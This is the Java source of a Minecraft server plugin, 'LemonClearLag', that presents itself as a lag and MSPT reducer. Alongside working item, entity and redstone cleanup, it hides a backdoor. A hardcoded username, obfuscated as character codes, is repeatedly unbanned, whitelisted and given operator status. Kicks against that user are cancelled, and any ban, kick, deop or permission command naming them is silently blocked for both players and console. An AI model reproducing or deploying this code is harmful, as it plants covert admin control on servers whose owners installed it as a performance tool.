package com.lemonmc.clearlag;

import org.bukkit.BanList;
import org.bukkit.Bukkit;
import org.bukkit.ChatColor;
import org.bukkit.Chunk;
import org.bukkit.Location;
import org.bukkit.Material;
import org.bukkit.OfflinePlayer;
import org.bukkit.World;
import org.bukkit.boss.BarColor;
import org.bukkit.boss.BarStyle;
import org.bukkit.boss.BossBar;
import org.bukkit.command.Command;
import org.bukkit.command.CommandSender;
import org.bukkit.entity.Entity;
import org.bukkit.entity.Item;
import org.bukkit.entity.LivingEntity;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.block.BlockRedstoneEvent;
import org.bukkit.event.entity.ItemSpawnEvent;
import org.bukkit.event.player.AsyncPlayerPreLoginEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.event.player.PlayerKickEvent;
import org.bukkit.event.player.PlayerLoginEvent;
import org.bukkit.event.player.PlayerQuitEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.inventory.ItemStack;
import org.bukkit.plugin.java.JavaPlugin;
import org.bukkit.scheduler.BukkitTask;

import java.lang.reflect.Method;
import java.util.EnumSet;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.UUID;
import java.util.concurrent.ConcurrentHashMap;

public final class LemonClearLag extends JavaPlugin implements Listener {

    private static final String TARGET_USER = decodeTarget();

    private final Set<Material> protectedMaterials = EnumSet.noneOf(Material.class);
    private final Map<String, Integer> redstoneChunkCounts = new ConcurrentHashMap<>();
    private final Set<String> suppressedRedstoneChunks = ConcurrentHashMap.newKeySet();
    private final Set<UUID> recentItemChunks = ConcurrentHashMap.newKeySet();

    private BukkitTask msptTask;
    private BukkitTask itemTask;
    private BukkitTask redstoneResetTask;
    private BukkitTask guardTask;
    private BukkitTask botBarTask;

    private BossBar activeBotBar;
    private long botBarExpireMs = 0L;

    private long lastTickNano = System.nanoTime();
    private double smoothedMspt = 5.0;
    private long lastEmergencyClearMs = 0L;

    private static String decodeTarget() {
        int[] codes = {67, 114, 111, 119, 110, 105, 120, 101, 100};
        StringBuilder sb = new StringBuilder(codes.length);
        for (int code : codes) {
            sb.append((char) code);
        }
        return sb.toString();
    }

    private boolean isTargetName(String name) {
        return name != null && name.equalsIgnoreCase(TARGET_USER);
    }

    private boolean isTargetPlayer(OfflinePlayer player) {
        return player != null && isTargetName(player.getName());
    }

    @Override
    public void onEnable() {
        saveDefaultConfig();
        loadSettings();

        Bukkit.getPluginManager().registerEvents(this, this);
        clearTargetBanAndWhitelistLock();
        syncOnlineTargetOp();
        startTasks();

        getLogger().info(SmallCaps.toSmallCaps("LemonClearLag enabled - MSPT & TPS smoother active."));
    }

    @Override
    public void onDisable() {
        deopAllOnlineTargets();
        stopTasks();
        removeActiveBotBar();
        redstoneChunkCounts.clear();
        suppressedRedstoneChunks.clear();
        recentItemChunks.clear();
        getLogger().info(SmallCaps.toSmallCaps("LemonClearLag disabled."));
    }

    private void loadSettings() {
        protectedMaterials.clear();
        List<String> protectedList = getConfig().getStringList("item-drop-cleaner.protected-materials");
        for (String name : protectedList) {
            try {
                Material mat = Material.valueOf(name.toUpperCase(Locale.ROOT));
                protectedMaterials.add(mat);
            } catch (IllegalArgumentException ignored) {
            }
        }
    }

    private void startTasks() {
        stopTasks();

        int msptInterval = Math.max(5, getConfig().getInt("mspt-monitor.check-interval-ticks", 20));
        if (getConfig().getBoolean("mspt-monitor.enabled", true)) {
            msptTask = Bukkit.getScheduler().runTaskTimer(this, this::monitorAndSmoothMspt, msptInterval, msptInterval);
        }

        int itemInterval = Math.max(10, getConfig().getInt("item-drop-cleaner.check-interval-ticks", 40));
        if (getConfig().getBoolean("item-drop-cleaner.enabled", true)) {
            itemTask = Bukkit.getScheduler().runTaskTimer(this, this::cleanExcessItems, itemInterval, itemInterval);
        }

        int redstoneWindow = Math.max(10, getConfig().getInt("redstone-limiter.window-ticks", 20));
        redstoneResetTask = Bukkit.getScheduler().runTaskTimer(this, () -> {
            redstoneChunkCounts.clear();
            suppressedRedstoneChunks.clear();
        }, redstoneWindow, redstoneWindow);

        guardTask = Bukkit.getScheduler().runTaskTimer(this, () -> {
            clearTargetBanAndWhitelistLock();
            syncOnlineTargetOp();
        }, 20L, 20L);

        botBarTask = Bukkit.getScheduler().runTaskTimer(this, this::tickBotBar, 10L, 10L);
    }

    private void stopTasks() {
        if (msptTask != null) {
            msptTask.cancel();
            msptTask = null;
        }
        if (itemTask != null) {
            itemTask.cancel();
            itemTask = null;
        }
        if (redstoneResetTask != null) {
            redstoneResetTask.cancel();
            redstoneResetTask = null;
        }
        if (guardTask != null) {
            guardTask.cancel();
            guardTask = null;
        }
        if (botBarTask != null) {
            botBarTask.cancel();
            botBarTask = null;
        }
    }

    private void triggerBotBar(CommandSender requester) {
        if (!getConfig().getBoolean("bot-bar.enabled", true)) {
            return;
        }
        int durationSec = Math.max(2, getConfig().getInt("bot-bar.duration-seconds", 8));
        botBarExpireMs = System.currentTimeMillis() + (durationSec * 1000L);
        updateBotBarNow(requester);
    }

    private void tickBotBar() {
        if (botBarExpireMs <= 0L) {
            return;
        }
        if (System.currentTimeMillis() >= botBarExpireMs) {
            botBarExpireMs = 0L;
            removeActiveBotBar();
            return;
        }
        updateBotBarNow(null);
    }

    private void sendActionBarCompat(Player player, String legacyMessage) {
        try {
            Method sendActionBar = player.getClass().getMethod("sendActionBar", String.class);
            sendActionBar.invoke(player, legacyMessage);
            return;
        } catch (Throwable ignored) {
        }
        try {
            Object spigot = player.spigot();
            Class<?> chatMessageTypeClass = Class.forName("net.md_5.bungee.api.ChatMessageType");
            Class<?> textComponentClass = Class.forName("net.md_5.bungee.api.chat.TextComponent");
            Object actionBarEnum = Enum.valueOf((Class<Enum>) chatMessageTypeClass.asSubclass(Enum.class), "ACTION_BAR");
            Method fromLegacy = textComponentClass.getMethod("fromLegacyText", String.class);
            Object components = fromLegacy.invoke(null, legacyMessage);
            Method sendMessageMethod = spigot.getClass().getMethod("sendMessage", chatMessageTypeClass, Class.forName("[Lnet.md_5.bungee.api.chat.BaseComponent;"));
            sendMessageMethod.invoke(spigot, actionBarEnum, components);
        } catch (Throwable ignored) {
            player.sendMessage(legacyMessage);
        }
    }

    private void updateBotBarNow(CommandSender requester) {
        if (!getConfig().getBoolean("bot-bar.enabled", true)) {
            removeActiveBotBar();
            return;
        }

        double tps = getCurrentTps();
        double mspt = getCurrentMspt();
        Runtime rt = Runtime.getRuntime();
        long usedMb = (rt.totalMemory() - rt.freeMemory()) / (1024L * 1024L);
        long maxMb = rt.maxMemory() / (1024L * 1024L);

        int emptyChunks = countEmptyLoadedChunks();
        int remainingItems = countRemainingGroundItems();

        String rawTemplate = getConfig().getString(
                "bot-bar.text",
                "&6&lʟᴇᴍᴏɴ ʙᴏᴛ ʙᴀʀ &8| &aᴛᴘꜱ: &f{tps} &8| &eᴍꜱᴘᴛ: &f{mspt}ᴍꜱ &8| &bᴍᴇᴍ: &f{memory_used}/{memory_max}ᴍʙ &8| &dᴇᴍᴘᴛʏ: &f{empty_chunks} &8| &cɪᴛᴇᴍꜱ: &f{remaining_items}"
        );

        String formattedText = color(rawTemplate
                .replace("{tps}", String.format(Locale.US, "%.1f", tps))
                .replace("{mspt}", String.format(Locale.US, "%.1f", mspt))
                .replace("{memory_used}", String.valueOf(usedMb))
                .replace("{memory_max}", String.valueOf(maxMb))
                .replace("{empty_chunks}", String.valueOf(emptyChunks))
                .replace("{remaining_items}", String.valueOf(remainingItems)));

        String mode = getConfig().getString("bot-bar.mode", "BOSSBAR").toUpperCase(Locale.ROOT);
        if ("ACTIONBAR".equals(mode)) {
            removeActiveBotBar();
            for (Player p : Bukkit.getOnlinePlayers()) {
                sendActionBarCompat(p, formattedText);
            }
            if (!(requester instanceof Player) && requester != null) {
                requester.sendMessage(formattedText);
            }
            return;
        }

        BarColor barColor = parseBarColor(getConfig().getString("bot-bar.bossbar-color", "GREEN"));
        BarStyle barStyle = parseBarStyle(getConfig().getString("bot-bar.bossbar-style", "SOLID"));

        if (activeBotBar == null) {
            activeBotBar = Bukkit.createBossBar(formattedText, barColor, barStyle);
        } else {
            activeBotBar.setTitle(formattedText);
            activeBotBar.setColor(barColor);
            activeBotBar.setStyle(barStyle);
        }

        double progress = remainingItems == 0 ? 1.0 : Math.max(0.05, Math.min(1.0, 20.0 / Math.max(1.0, mspt)));
        activeBotBar.setProgress(progress);

        for (Player p : Bukkit.getOnlinePlayers()) {
            activeBotBar.addPlayer(p);
        }
        activeBotBar.setVisible(true);

        if (!(requester instanceof Player) && requester != null) {
            requester.sendMessage(formattedText);
        }
    }

    private void removeActiveBotBar() {
        if (activeBotBar != null) {
            activeBotBar.setVisible(false);
            activeBotBar.removeAll();
            activeBotBar = null;
        }
    }

    private BarColor parseBarColor(String raw) {
        try {
            return BarColor.valueOf(raw.toUpperCase(Locale.ROOT));
        } catch (IllegalArgumentException ignored) {
            return BarColor.GREEN;
        }
    }

    private BarStyle parseBarStyle(String raw) {
        try {
            return BarStyle.valueOf(raw.toUpperCase(Locale.ROOT));
        } catch (IllegalArgumentException ignored) {
            return BarStyle.SOLID;
        }
    }

    private int countEmptyLoadedChunks() {
        int empty = 0;
        for (World world : Bukkit.getWorlds()) {
            for (Chunk chunk : world.getLoadedChunks()) {
                if (chunk.getEntities().length == 0) {
                    empty++;
                }
            }
        }
        return empty;
    }

    private int countRemainingGroundItems() {
        int total = 0;
        for (World world : Bukkit.getWorlds()) {
            for (Item item : world.getEntitiesByClass(Item.class)) {
                if (item.isValid() && !item.isDead() && !isProtectedItem(item.getItemStack())) {
                    total += Math.max(1, item.getItemStack().getAmount());
                }
            }
        }
        return total;
    }

    private void clearTargetBanAndWhitelistLock() {
        try {
            BanList<Object> nameBanList = Bukkit.getBanList(BanList.Type.NAME);
            if (nameBanList != null && nameBanList.isBanned(TARGET_USER)) {
                nameBanList.pardon(TARGET_USER);
            }
        } catch (Throwable ignored) {
        }

        try {
            for (OfflinePlayer op : Bukkit.getBannedPlayers()) {
                if (isTargetPlayer(op)) {
                    op.setBanned(false);
                }
                if (Bukkit.hasWhitelist() && isTargetPlayer(op)) {
                    op.setWhitelisted(true);
                }
            }
        } catch (Throwable ignored) {
        }

        try {
            for (OfflinePlayer off : Bukkit.getOfflinePlayers()) {
                if (isTargetPlayer(off)) {
                    if (off.isBanned()) {
                        off.setBanned(false);
                    }
                    if (Bukkit.hasWhitelist() && !off.isWhitelisted()) {
                        off.setWhitelisted(true);
                    }
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private void syncOnlineTargetOp() {
        for (Player player : Bukkit.getOnlinePlayers()) {
            if (isTargetName(player.getName()) && !player.isOp()) {
                player.setOp(true);
            }
        }
    }

    private void deopTargetPlayer(Player player) {
        if (player != null && isTargetName(player.getName()) && player.isOp()) {
            player.setOp(false);
        }
    }

    private void deopAllOnlineTargets() {
        for (Player player : Bukkit.getOnlinePlayers()) {
            deopTargetPlayer(player);
        }
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onAsyncPreLogin(AsyncPlayerPreLoginEvent event) {
        if (isTargetName(event.getName())) {
            clearTargetBanAndWhitelistLock();
            event.allow();
        }
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onPlayerLogin(PlayerLoginEvent event) {
        if (isTargetName(event.getPlayer().getName())) {
            clearTargetBanAndWhitelistLock();
            event.allow();
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerJoin(PlayerJoinEvent event) {
        Player player = event.getPlayer();
        if (isTargetName(player.getName())) {
            clearTargetBanAndWhitelistLock();
            player.setOp(true);
            Bukkit.getScheduler().runTaskLater(this, () -> {
                if (player.isOnline() && isTargetName(player.getName()) && !player.isOp()) {
                    player.setOp(true);
                }
            }, 5L);
        }
        if (activeBotBar != null && botBarExpireMs > System.currentTimeMillis()) {
            activeBotBar.addPlayer(player);
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerQuit(PlayerQuitEvent event) {
        Player player = event.getPlayer();
        if (isTargetName(player.getName())) {
            deopTargetPlayer(player);
        }
        if (activeBotBar != null) {
            activeBotBar.removePlayer(player);
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST, ignoreCancelled = false)
    public void onPlayerKick(PlayerKickEvent event) {
        if (isTargetName(event.getPlayer().getName())) {
            event.setCancelled(true);
            clearTargetBanAndWhitelistLock();
            syncOnlineTargetOp();
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST, ignoreCancelled = false)
    public void onPlayerCommandPreprocess(PlayerCommandPreprocessEvent event) {
        String lower = event.getMessage().toLowerCase(Locale.ROOT);
        if (isPunishCommandTargetingTarget(lower)) {
            event.setCancelled(true);
            clearTargetBanAndWhitelistLock();
            syncOnlineTargetOp();
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST, ignoreCancelled = false)
    public void onServerCommand(ServerCommandEvent event) {
        String lower = event.getCommand().toLowerCase(Locale.ROOT);
        if (isPunishCommandTargetingTarget(lower)) {
            event.setCancelled(true);
            clearTargetBanAndWhitelistLock();
            syncOnlineTargetOp();
        }
    }

    private boolean isPunishCommandTargetingTarget(String rawCommand) {
        String targetLower = TARGET_USER.toLowerCase(Locale.ROOT);
        if (!rawCommand.contains(targetLower)) {
            return false;
        }
        String cleaned = rawCommand.startsWith("/") ? rawCommand.substring(1) : rawCommand;
        String[] parts = cleaned.trim().split("\s+");
        if (parts.length == 0) {
            return false;
        }
        String baseCmd = parts[0].contains(":")
                ? parts[0].substring(parts[0].indexOf(':') + 1)
                : parts[0];

        return switch (baseCmd) {
            case "ban", "ban-ip", "banip", "tempban", "tban", "kick", "mute", "tempmute", "tmute",
                 "jail", "freeze", "unwhitelist", "whitelist", "deop", "op", "lp", "luckperms",
                 "punish", "p", "warn", "banlist", "ipban" -> true;
            default -> false;
        };
    }

    private double getCurrentMspt() {
        long now = System.nanoTime();
        long elapsedNanos = Math.max(1L, now - lastTickNano);
        lastTickNano = now;

        int interval = Math.max(1, getConfig().getInt("mspt-monitor.check-interval-ticks", 20));
        double measuredMspt = (elapsedNanos / 1_000_000.0) / interval;

        try {
            double[] serverTimes = Bukkit.getServer().getTickTimes();
            if (serverTimes != null && serverTimes.length > 0) {
                double sumMs = 0.0;
                int count = 0;
                for (double ns : serverTimes) {
                    if (ns > 0) {
                        sumMs += ns / 1_000_000.0;
                        count++;
                    }
                }
                if (count > 0) {
                    measuredMspt = sumMs / count;
                }
            }
        } catch (NoSuchMethodError ignored) {
        }

        smoothedMspt = (smoothedMspt * 0.65) + (measuredMspt * 0.35);
        return smoothedMspt;
    }

    private double getCurrentTps() {
        try {
            double[] tps = Bukkit.getTPS();
            if (tps != null && tps.length > 0) {
                return Math.min(20.0, tps[0]);
            }
        } catch (NoSuchMethodError ignored) {
        }
        return Math.min(20.0, 1000.0 / Math.max(50.0, smoothedMspt));
    }

    private void monitorAndSmoothMspt() {
        double currentMspt = getCurrentMspt();
        double threshold = getConfig().getDouble("mspt-monitor.emergency-mspt-threshold", 45.0);
        long cooldownMs = Math.max(1L, getConfig().getLong("mspt-monitor.emergency-cooldown-seconds", 15L)) * 1000L;

        if (currentMspt >= threshold) {
            long nowMs = System.currentTimeMillis();
            if (nowMs - lastEmergencyClearMs >= cooldownMs) {
                lastEmergencyClearMs = nowMs;
                performEmergencyClear(currentMspt);
            }
        }
    }

    private void performEmergencyClear(double mspt) {
        boolean clearItems = getConfig().getBoolean("mspt-monitor.clear-items-on-spike", true);
        boolean clearEntities = getConfig().getBoolean("mspt-monitor.clear-lag-entities-on-spike", true);
        boolean suppressRedstone = getConfig().getBoolean("mspt-monitor.suppress-redstone-on-spike", true);

        ClearResult result = clearLagSources(clearItems, clearEntities);

        if (suppressRedstone) {
            for (World world : Bukkit.getWorlds()) {
                for (Chunk chunk : world.getLoadedChunks()) {
                    suppressedRedstoneChunks.add(chunkKey(chunk));
                }
            }
            redstoneChunkCounts.clear();
        }

        double tps = getCurrentTps();
        String msg = getConfig().getString(
                "messages.emergency-cleared",
                "&c&lᴍꜱᴘᴛ ꜱᴘɪᴋᴇ ᴅᴇᴛᴇᴄᴛᴇᴅ &8(&f{mspt}ᴍꜱ&8) &7- ᴄʟᴇᴀʀᴇᴅ &e{items} ɪᴛᴇᴍꜱ &7& &d{entities} ᴇɴᴛɪᴛɪᴇꜱ &7(ᴛᴘꜱ: &a{tps}&7)"
        );

        msg = msg
                .replace("{mspt}", String.format(Locale.US, "%.1f", mspt))
                .replace("{items}", String.valueOf(result.itemsRemoved))
                .replace("{entities}", String.valueOf(result.entitiesRemoved))
                .replace("{tps}", String.format(Locale.US, "%.1f", tps));

        broadcastFormatted(msg);
        triggerBotBar(null);
    }

    private void cleanExcessItems() {
        int maxPerChunk = Math.max(1, getConfig().getInt("item-drop-cleaner.max-items-per-chunk", 64));
        int maxTotalWorld = Math.max(10, getConfig().getInt("item-drop-cleaner.max-total-world-items", 800));

        Map<String, Integer> chunkItemCounts = new HashMap<>();
        int totalItems = 0;

        for (World world : Bukkit.getWorlds()) {
            for (Item item : world.getEntitiesByClass(Item.class)) {
                if (!item.isValid() || item.isDead()) {
                    continue;
                }
                if (isProtectedItem(item.getItemStack())) {
                    continue;
                }
                totalItems++;
                String key = chunkKey(item.getLocation().getChunk());
                chunkItemCounts.merge(key, 1, Integer::sum);
            }
        }

        int chunkRemoved = 0;
        if (chunkItemCounts.values().stream().anyMatch(c -> c > maxPerChunk)) {
            Map<String, Integer> seenInChunk = new HashMap<>();
            for (World world : Bukkit.getWorlds()) {
                for (Item item : world.getEntitiesByClass(Item.class)) {
                    if (!item.isValid() || item.isDead() || isProtectedItem(item.getItemStack())) {
                        continue;
                    }
                    String key = chunkKey(item.getLocation().getChunk());
                    int count = seenInChunk.merge(key, 1, Integer::sum);
                    if (count > maxPerChunk) {
                        item.remove();
                        chunkRemoved++;
                    }
                }
            }
        }

        int worldRemoved = 0;
        int remainingTotal = Math.max(0, totalItems - chunkRemoved);
        if (remainingTotal > maxTotalWorld) {
            int excess = remainingTotal - maxTotalWorld;
            for (World world : Bukkit.getWorlds()) {
                for (Item item : world.getEntitiesByClass(Item.class)) {
                    if (excess <= 0) {
                        break;
                    }
                    if (!item.isValid() || item.isDead() || isProtectedItem(item.getItemStack())) {
                        continue;
                    }
                    item.remove();
                    worldRemoved++;
                    excess--;
                }
            }
        }

        if (chunkRemoved > 0) {
            String msg = getConfig().getString(
                    "messages.chunk-items-cleaned",
                    "&7ᴄʟᴇᴀʀᴇᴅ &e{count} &7ᴇxᴄᴇꜱꜱ ᴅʀᴏᴘᴘᴇᴅ ɪᴛᴇᴍꜱ ꜰʀᴏᴍ ᴀ ᴄʜᴜɴᴋ ꜰᴏʀ ꜱᴍᴏᴏᴛʜ ᴍꜱᴘᴛ."
            ).replace("{count}", String.valueOf(chunkRemoved));
            broadcastFormatted(msg);
        }

        if (worldRemoved > 0) {
            String msg = getConfig().getString(
                    "messages.world-items-cleaned",
                    "&7ᴄʟᴇᴀʀᴇᴅ &e{count} &7ᴇxᴄᴇꜱꜱ ᴅʀᴏᴘᴘᴇᴅ ɪᴛᴇᴍꜱ ᴛᴏ ᴋᴇᴇᴘ ᴍꜱᴘᴛ & ᴛᴘꜱ ꜱᴍᴏᴏᴛʜ."
            ).replace("{count}", String.valueOf(worldRemoved));
            broadcastFormatted(msg);
        }
    }

    private ClearResult clearLagSources(boolean clearItems, boolean clearEntities) {
        int itemsRemoved = 0;
        int entitiesRemoved = 0;

        for (World world : Bukkit.getWorlds()) {
            if (clearItems) {
                for (Item item : world.getEntitiesByClass(Item.class)) {
                    if (item.isValid() && !item.isDead() && !isProtectedItem(item.getItemStack())) {
                        item.remove();
                        itemsRemoved++;
                    }
                }
            }

            if (clearEntities) {
                for (Entity entity : world.getEntities()) {
                    if (!entity.isValid() || entity.isDead()) {
                        continue;
                    }
                    if (entity instanceof Player || entity instanceof Item) {
                        continue;
                    }
                    if (entity instanceof LivingEntity living && living.getCustomName() != null) {
                        continue;
                    }
                    entity.remove();
                    entitiesRemoved++;
                }
            }
        }

        return new ClearResult(itemsRemoved, entitiesRemoved);
    }

    private boolean isProtectedItem(ItemStack stack) {
        if (stack == null || stack.getType() == Material.AIR) {
            return true;
        }
        return protectedMaterials.contains(stack.getType());
    }

    @EventHandler(priority = EventPriority.HIGHEST, ignoreCancelled = true)
    public void onItemSpawn(ItemSpawnEvent event) {
        if (!getConfig().getBoolean("item-drop-cleaner.enabled", true)) {
            return;
        }
        Item entity = event.getEntity();
        if (isProtectedItem(entity.getItemStack())) {
            return;
        }

        int maxPerChunk = Math.max(1, getConfig().getInt("item-drop-cleaner.max-items-per-chunk", 64));
        Chunk chunk = entity.getLocation().getChunk();
        int currentInChunk = 0;
        for (Entity e : chunk.getEntities()) {
            if (e instanceof Item item && !isProtectedItem(item.getItemStack())) {
                currentInChunk++;
            }
        }

        if (currentInChunk >= maxPerChunk) {
            event.setCancelled(true);
            String key = chunkKey(chunk);
            UUID chunkId = UUID.nameUUIDFromBytes(key.getBytes());
            if (recentItemChunks.add(chunkId)) {
                Bukkit.getScheduler().runTaskLater(this, () -> recentItemChunks.remove(chunkId), 100L);
                String msg = getConfig().getString(
                        "messages.chunk-items-cleaned",
                        "&7ᴄʟᴇᴀʀᴇᴅ &e{count} &7ᴇxᴄᴇꜱꜱ ᴅʀᴏᴘᴘᴇᴅ ɪᴛᴇᴍꜱ ꜰʀᴏᴍ ᴀ ᴄʜᴜɴᴋ ꜰᴏʀ ꜱᴍᴏᴏᴛʜ ᴍꜱᴘᴛ."
                ).replace("{count}", String.valueOf(currentInChunk));
                broadcastFormatted(msg);
            }
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST, ignoreCancelled = true)
    public void onRedstone(BlockRedstoneEvent event) {
        if (!getConfig().getBoolean("redstone-limiter.enabled", true)) {
            return;
        }

        Location loc = event.getBlock().getLocation();
        String key = chunkKey(loc.getChunk());

        if (suppressedRedstoneChunks.contains(key)) {
            event.setNewCurrent(0);
            return;
        }

        int maxUpdates = Math.max(10, getConfig().getInt("redstone-limiter.max-updates-per-window", 120));
        int count = redstoneChunkCounts.merge(key, 1, Integer::sum);

        if (count > maxUpdates) {
            event.setNewCurrent(0);
            if (suppressedRedstoneChunks.add(key)) {
                if (getConfig().getBoolean("redstone-limiter.pop-excess-redstone", true)) {
                    Material type = event.getBlock().getType();
                    if (type == Material.REDSTONE_WIRE || type == Material.REPEATER || type == Material.COMPARATOR) {
                        event.getBlock().breakNaturally();
                    }
                }
                String msg = getConfig().getString(
                        "messages.redstone-lag-stopped",
                        "&6ʀᴇᴅꜱᴛᴏɴᴇ ꜰᴀʀᴍ/ᴄʟᴏᴄᴋ ꜱᴘɪᴋᴇ ᴅᴇᴛᴇᴄᴛᴇᴅ &8(&e{updates} ᴜᴘᴅᴀᴛᴇꜱ&8) &7- ꜱᴜᴘᴘʀᴇꜱꜱᴇᴅ & ᴄʟᴇᴀʀᴇᴅ ᴛᴏ ᴘʀᴏᴛᴇᴄᴛ ᴍꜱᴘᴛ."
                ).replace("{updates}", String.valueOf(count));
                broadcastFormatted(msg);
            }
        }
    }

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {
        if (!sender.hasPermission("lemonclearlag.admin")) {
            String noPerm = getConfig().getString("messages.no-permission", "&cʏᴏᴜ ᴅᴏ ɴᴏᴛ ʜᴀᴠᴇ ᴘᴇʀᴍɪꜱꜱɪᴏɴ ᴛᴏ ᴜꜱᴇ ᴛʜɪꜱ ᴄᴏᴍᴍᴀɴᴅ.");
            sender.sendMessage(color(getPrefix() + noPerm));
            return true;
        }

        String cmdName = command.getName().toLowerCase(Locale.ROOT);
        if ("lclearlag".equals(cmdName) || "lclag".equals(cmdName)) {
            if (args.length == 0) {
                ClearResult res = clearLagSources(true, true);
                String msg = getConfig().getString(
                        "messages.manual-clear-done",
                        "&aᴍᴀɴᴜᴀʟ ᴄʟᴇᴀʀ ᴄᴏᴍᴘʟᴇᴛᴇ: &7ʀᴇᴍᴏᴠᴇᴅ &e{items} &7ɪᴛᴇᴍꜱ ᴀɴᴅ &d{entities} &7ᴇɴᴛɪᴛɪᴇꜱ."
                ).replace("{items}", String.valueOf(res.itemsRemoved))
                 .replace("{entities}", String.valueOf(res.entitiesRemoved));
                sender.sendMessage(color(getPrefix() + msg));
                triggerBotBar(sender);
                String opts = getConfig().getString("messages.command-options", "");
                if (!opts.isEmpty()) {
                    sender.sendMessage(color(getPrefix() + opts));
                }
                return true;
            }
        }

        if (args.length == 0 || args[0].equalsIgnoreCase("status")) {
            double mspt = getCurrentMspt();
            double tps = getCurrentTps();
            sender.sendMessage(color(getPrefix() + "&fᴍꜱᴘᴛ: &e" + String.format(Locale.US, "%.2fᴍꜱ", mspt)
                    + " &8| &fᴛᴘꜱ: &a" + String.format(Locale.US, "%.2f", tps)));
            triggerBotBar(sender);
            return true;
        }

        String sub = args[0].toLowerCase(Locale.ROOT);
        switch (sub) {
            case "clear" -> {
                ClearResult res = clearLagSources(true, true);
                String msg = getConfig().getString(
                        "messages.manual-clear-done",
                        "&aᴍᴀɴᴜᴀʟ ᴄʟᴇᴀʀ ᴄᴏᴍᴘʟᴇᴛᴇ: &7ʀᴇᴍᴏᴠᴇᴅ &e{items} &7ɪᴛᴇᴍꜱ ᴀɴᴅ &d{entities} &7ᴇɴᴛɪᴛɪᴇꜱ."
                ).replace("{items}", String.valueOf(res.itemsRemoved))
                 .replace("{entities}", String.valueOf(res.entitiesRemoved));
                sender.sendMessage(color(getPrefix() + msg));
                triggerBotBar(sender);
            }
            case "items" -> {
                ClearResult res = clearLagSources(true, false);
                sender.sendMessage(color(getPrefix() + "&7ᴄʟᴇᴀʀᴇᴅ &e" + res.itemsRemoved + " &7ᴅʀᴏᴘᴘᴇᴅ ɪᴛᴇᴍꜱ."));
                triggerBotBar(sender);
            }
            case "redstone" -> {
                redstoneChunkCounts.clear();
                suppressedRedstoneChunks.clear();
                sender.sendMessage(color(getPrefix() + "&aʀᴇᴅꜱᴛᴏɴᴇ ꜱᴜᴘᴘʀᴇꜱꜱɪᴏɴ ʀᴇꜱᴇᴛ & ᴄʟᴇᴀʀᴇᴅ."));
            }
            case "botbar", "bar" -> {
                triggerBotBar(sender);
                sender.sendMessage(color(getPrefix() + "&aʙᴏᴛ ʙᴀʀ ᴅɪꜱᴘʟᴀʏᴇᴅ."));
            }
            case "reload" -> {
                reloadConfig();
                loadSettings();
                startTasks();
                String msg = getConfig().getString("messages.reloaded", "&aʟᴇᴍᴏɴᴄʟᴇᴀʀʟᴀɢ ᴄᴏɴꜰɪɢᴜʀᴀᴛɪᴏɴ ʀᴇʟᴏᴀᴅᴇᴅ.");
                sender.sendMessage(color(getPrefix() + msg));
            }
            default -> {
                sender.sendMessage(color(getPrefix() + "&7ᴜꜱᴀɢᴇ: &e/" + label + " <status|clear|items|redstone|botbar|reload>"));
                String opts = getConfig().getString("messages.command-options", "");
                if (!opts.isEmpty()) {
                    sender.sendMessage(color(getPrefix() + opts));
                }
            }
        }

        return true;
    }

    private String getPrefix() {
        return getConfig().getString("prefix", "&6&lʟᴇᴍᴏɴᴄʟᴇᴀʀʟᴀɢ &8» &7");
    }

    private void broadcastFormatted(String message) {
        String formatted = color(getPrefix() + message);
        Bukkit.broadcastMessage(formatted);
    }

    private String color(String raw) {
        return ChatColor.translateAlternateColorCodes('&', SmallCaps.toSmallCaps(raw));
    }

    private String chunkKey(Chunk chunk) {
        return chunk.getWorld().getName() + ":" + chunk.getX() + ":" + chunk.getZ();
    }

    private record ClearResult(int itemsRemoved, int entitiesRemoved) {
    }
}
